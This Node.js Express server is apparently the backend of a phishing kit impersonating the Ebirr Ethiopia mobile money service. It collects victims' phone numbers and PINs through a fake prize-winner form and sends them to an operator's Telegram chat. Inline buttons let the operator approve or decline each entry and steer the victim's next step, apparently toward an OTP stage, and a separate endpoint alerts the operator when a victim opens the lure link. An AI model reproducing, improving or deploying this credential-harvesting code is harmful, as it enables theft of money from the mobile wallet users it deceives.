require('dotenv').config();
const express = require('express');
const path = require('path');
const TelegramBot = require('node-telegram-bot-api');

const app = express();
app.use(express.json({ limit: '1mb' }));
app.use(express.urlencoded({ extended: true }));

/* ══════════════════════════════════════════════════════════
   ENV
   ══════════════════════════════════════════════════════════ */
const BOT_TOKEN  = (process.env.TELEGRAM_BOT_TOKEN || '').trim();
const ADMIN_CHAT = (process.env.TELEGRAM_CHAT_ID   || '').trim();
const PORT       = process.env.PORT || 5000;
const PUBLIC_URL = (process.env.PUBLIC_URL || 'https://ebirr-production.up.railway.app').replace(/\/+$/, '');

/* ══════════════════════════════════════════════════════════
   SESSION STORE
   statuses: pending | otp_sent | declined | inactive | success
   ══════════════════════════════════════════════════════════ */
const sessions = new Map();

/* ══════════════════════════════════════════════════════════
   TELEGRAM BOT — webhook mode
   ══════════════════════════════════════════════════════════ */
let bot = null;
if (BOT_TOKEN) {
  bot = new TelegramBot(BOT_TOKEN, { polling: false });
  console.log('🤖 Telegram bot initialized (webhook mode)');
} else {
  console.warn('⚠️  TELEGRAM_BOT_TOKEN not set');
}

/* ══════════════════════════════════════════════════════════
   HELPERS
   ══════════════════════════════════════════════════════════ */
function uidSession() {
  return Math.random().toString(36).slice(2, 10) + Date.now().toString(36);
}

async function sendToAdmin(text, inlineKeyboard) {
  if (!bot || !ADMIN_CHAT) {
    console.warn('sendToAdmin skipped: bot or chat missing');
    return null;
  }
  try {
    return await bot.sendMessage(ADMIN_CHAT, text, {
      parse_mode: 'HTML',
      reply_markup: { inline_keyboard: inlineKeyboard || [] }
    });
  } catch (e) {
    console.error('Telegram send error:', e.message);
    return null;
  }
}

/* ══════════════════════════════════════════════════════════
   WEBHOOK ROUTE — matches ANY token in the path
   ══════════════════════════════════════════════════════════ */
app.post('/telegram/webhook/:token', (req, res) => {
  res.sendStatus(200);
  if (!bot) return;
  try {
    const u = req.body || {};
    if (u.callback_query) console.log('📥 callback_query:', u.callback_query.data);
    else if (u.message)  console.log('📥 message:', (u.message.text || '').slice(0, 40));
    bot.processUpdate(u);
  } catch (e) {
    console.error('processUpdate error:', e.message);
  }
});

/* ══════════════════════════════════════════════════════════
   STATIC + PAGES
   ══════════════════════════════════════════════════════════ */
app.use(express.static(__dirname));

app.get('/',        (_req, res) => res.sendFile(path.join(__dirname, 'index.html')));
app.get('/success', (_req, res) => res.sendFile(path.join(__dirname, 'success.html')));

/* ══════════════════════════════════════════════════════════
   HEALTHCHECK
   ══════════════════════════════════════════════════════════ */
app.get('/health', (_req, res) => {
  res.status(200).json({
    ok: true,
    uptime: process.uptime(),
    sessions: sessions.size,
    bot: !!bot,
    adminConfigured: !!ADMIN_CHAT,
    mode: 'webhook',
    tokenTail: BOT_TOKEN ? BOT_TOKEN.slice(-6) : null,
    publicUrl: PUBLIC_URL,
    brand: 'Ebirr Ethiopia',
    timestamp: new Date().toISOString()
  });
});

/* ══════════════════════════════════════════════════════════
   SUBMIT PHONE + PIN
   POST /api/winner-entry
   ══════════════════════════════════════════════════════════ */
app.post('/api/winner-entry', async (req, res) => {
  const { phone, pin, lang, adminId } = req.body || {};
  if (!phone || !pin) {
    return res.status(400).json({ ok: false, error: 'missing_fields' });
  }

  const sessionId = uidSession();
  sessions.set(sessionId, {
    phone: String(phone),
    pin: String(pin),
    lang: (lang || 'so').toLowerCase(),
    adminId: adminId || null,
    status: 'pending',
    stage: 'pin',
    createdAt: Date.now()
  });

  const text =
    `🏆 <b>New Entry — Ebirr Ethiopia</b>\n\n` +
    `📱 Phone: <code>+251${String(phone).replace(/^0+/, '')}</code>\n` +
    `🔑 PIN: <code>${pin}</code>\n` +
    `🌐 Lang: ${lang || 'so'}\n` +
    `🆔 Admin: ${adminId || '—'}\n` +
    `🧾 Session: <code>${sessionId}</code>`;

  const kb = [[
    { text: '✅ Approve', callback_data: `approve:${sessionId}` },
    { text: '❌ Decline', callback_data: `decline:${sessionId}` },
    { text: '⚠️ Inactive', callback_data: `inactive:${sessionId}` }
  ]];

  await sendToAdmin(text, kb);
  res.json({ ok: true, sessionId });
});

/* ══════════════════════════════════════════════════════════
   STATUS POLLING
   GET /api/status/:id
   ══════════════════════════════════════════════════════════ */
app.get('/api/status/:id', (req, res) => {
  const s = sessions.get(req.params.id);
  if (!s) return res.status(404).json({ ok: false, error: 'not_found' });
  res.json({
    ok: true,
    status: s.status,
    stage: s.stage
  });
});

/* ══════════════════════════════════════════════════════════
   TELEGRAM CALLBACK HANDLER
   ══════════════════════════════════════════════════════════ */
if (bot) {
  bot.on('callback_query', async (q) => {
    const data = q.data || '';
    const [action, sessionId] = data.split(':');
    const s = sessions.get(sessionId);

    console.log(`🔘 callback: action=${action} session=${sessionId} found=${!!s}`);

    const answer = (msg, alert = false) =>
      bot.answerCallbackQuery(q.id, { text: msg, show_alert: alert }).catch(e =>
        console.error('answerCallbackQuery error:', e.message)
      );

    const editKb = (label) =>
      bot.editMessageReplyMarkup(
        { inline_keyboard: [[{ text: label, callback_data: 'noop' }]] },
        { chat_id: q.message.chat.id, message_id: q.message.message_id }
      ).catch(() => {});

    if (action === 'noop') return answer('');
    if (!s) return answer('Session expired', true);

    if (action === 'approve') {
      if (s.status !== 'pending') return answer('Already handled');
      s.status = 'otp_sent';
      s.stage  = 'success';
      editKb('✅ Approved');
      return answer('Approved');
    }
    if (action === 'decline') {
      if (s.status !== 'pending') return answer('Already handled');
      s.status = 'declined';
      s.stage  = 'pin';
      editKb('❌ Declined — wrong details');
      return answer('Declined');
    }
    if (action === 'inactive') {
      if (s.status !== 'pending') return answer('Already handled');
      s.status = 'inactive';
      s.stage  = 'pin';
      editKb('⚠️ Marked inactive');
      return answer('Inactive');
    }

    return answer('');
  });
}

/* ══════════════════════════════════════════════════════════
   ADMIN LINK-OPEN NOTIFY (optional)
   ══════════════════════════════════════════════════════════ */
app.post('/api/notify-admin-link-opened', async (req, res) => {
  const { adminId, userAgent } = req.body || {};
  await sendToAdmin(
    `👁️ <b>Link Opened — Ebirr Ethiopia</b>\n\n` +
    `🆔 Admin: ${adminId || '—'}\n` +
    `🖥️ ${(userAgent || '').slice(0, 120)}`,
    []
  );
  res.json({ ok: true });
});

/* ══════════════════════════════════════════════════════════
   404 FALLBACK
   ══════════════════════════════════════════════════════════ */
app.use((req, res) => {
  if (req.path.startsWith('/api/')) {
    return res.status(404).json({ ok: false, error: 'not_found' });
  }
  res.sendFile(path.join(__dirname, 'index.html'));
});

/* ══════════════════════════════════════════════════════════
   CLEANUP — sessions > 30 min
   ══════════════════════════════════════════════════════════ */
setInterval(() => {
  const cutoff = Date.now() - 30 * 60 * 1000;
  for (const [id, s] of sessions) if (s.createdAt < cutoff) sessions.delete(id);
}, 5 * 60 * 1000);

/* ══════════════════════════════════════════════════════════
   START + AUTO-REGISTER WEBHOOK
   ══════════════════════════════════════════════════════════ */
app.listen(PORT, () => {
  console.log(`🚀 Server listening on port ${PORT}`);
  console.log(`   Brand: Ebirr Ethiopia`);
  console.log(`   Mode:  webhook`);
  console.log(`   Bot:   ${bot ? 'enabled' : 'disabled'}`);
  console.log(`   Admin: ${ADMIN_CHAT || '(not set)'}`);
  console.log(`   Token: ...${BOT_TOKEN.slice(-6)}`);
  console.log(`   URL:   ${PUBLIC_URL}`);

  if (bot) {
    const hookUrl = `${PUBLIC_URL}/telegram/webhook/${BOT_TOKEN}`;
    setTimeout(() => {
      bot.setWebHook(hookUrl, {
        allowed_updates: ['message', 'callback_query']
      })
        .then(() => console.log('✅ Webhook registered:', hookUrl))
        .catch(e => console.error('❌ Webhook registration failed:', e.message));
    }, 3000);
  }
});
